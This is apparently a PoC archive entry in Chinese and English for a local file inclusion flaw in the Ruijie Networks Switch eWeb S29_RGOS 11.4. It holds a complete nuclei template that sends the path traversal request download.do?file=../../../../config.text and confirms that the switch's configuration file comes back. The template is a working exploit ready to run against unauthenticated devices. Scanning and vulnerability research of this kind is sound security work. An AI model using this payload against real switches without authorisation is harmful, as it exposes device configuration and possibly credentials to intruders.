---
title: 'ruijie-networks-lfi: Ruijie Networks Switch eWeb S29_RGOS 11.4 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: Ruijie Networks Switch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-networks-lfi.yaml
biupoc_url: https://poc.biu.life/ti/YACNqcWuaDT1ly6fUEaZyrlFvUzmDBgxwLgF6RAmWYQP_2NvvIc2MbwfFBBCkH0mbkr0oAHpjvO28XxK_6R2c6_RtXaLfUkhGrxnqPCjpLsB7aRHnPicPwlXurwy2kHWrFRn6Q
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-networks-lfi.yaml
- https://www.exploit-db.com/exploits/48755
- https://beaglesecurity.com/blog/vulnerability/ruijie-networks-switch-eweb-s29rgos-lfi.html
- https://s4e.io/tools/ruijie-networks-switch-eweb-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2020080105
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# ruijie-networks-lfi: Ruijie Networks Switch eWeb S29_RGOS 11.4 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YACNqcWuaDT1ly6fUEaZyrlFvUzmDBgxwLgF6RAmWYQP_2NvvIc2MbwfFBBCkH0mbkr0oAHpjvO28XxK_6R2c6_RtXaLfUkhGrxnqPCjpLsB7aRHnPicPwlXurwy2kHWrFRn6Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruijie Networks Switch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruijie Networks Switch eWeb S29_RGOS 11.4 is vulnerable to local file inclusion and allows remote unauthenticated attackers to access locally stored files and retrieve their content via the 'download.do' endpoint.

## PoC

```yaml
id: ruijie-networks-lfi

info:
  name: Ruijie Networks Switch eWeb S29_RGOS 11.4 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: Ruijie Networks Switch eWeb S29_RGOS 11.4 is vulnerable to local file inclusion and allows remote unauthenticated attackers to access locally stored files and retrieve their content via the 'download.do' endpoint.
  reference:
    - https://exploit-db.com/exploits/48755
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: ruijie,lfi,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/download.do?file=../../../../config.text"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'filename="config.text"'
          - "Content-Type: application/octet-stream"
        part: header

      - type: word
        words:
          - "version S29_RGOS 11.4"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f099b40e34a950a5de36b1464e17887cc2e0c0f9cf12172f22b0cbd52faacfb7022100d7c804c031014f8d6477eaf4b183bc378038ae9d6b236213728e62f82d0cb5f1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruijie-networks-lfi-ruijie-networks-switch-eweb-s29-rgos-11-4-local-file-inclusion.yaml`](../../pocs/2025/2025_ruijie-networks-lfi-ruijie-networks-switch-eweb-s29-rgos-11-4-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/ruijie/ruijie-networks-lfi.yaml
- https://www.exploit-db.com/exploits/48755
- https://beaglesecurity.com/blog/vulnerability/ruijie-networks-switch-eweb-s29rgos-lfi.html
- https://s4e.io/tools/ruijie-networks-switch-eweb-local-file-inclusion
- https://cxsecurity.com/issue/WLB-2020080105
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
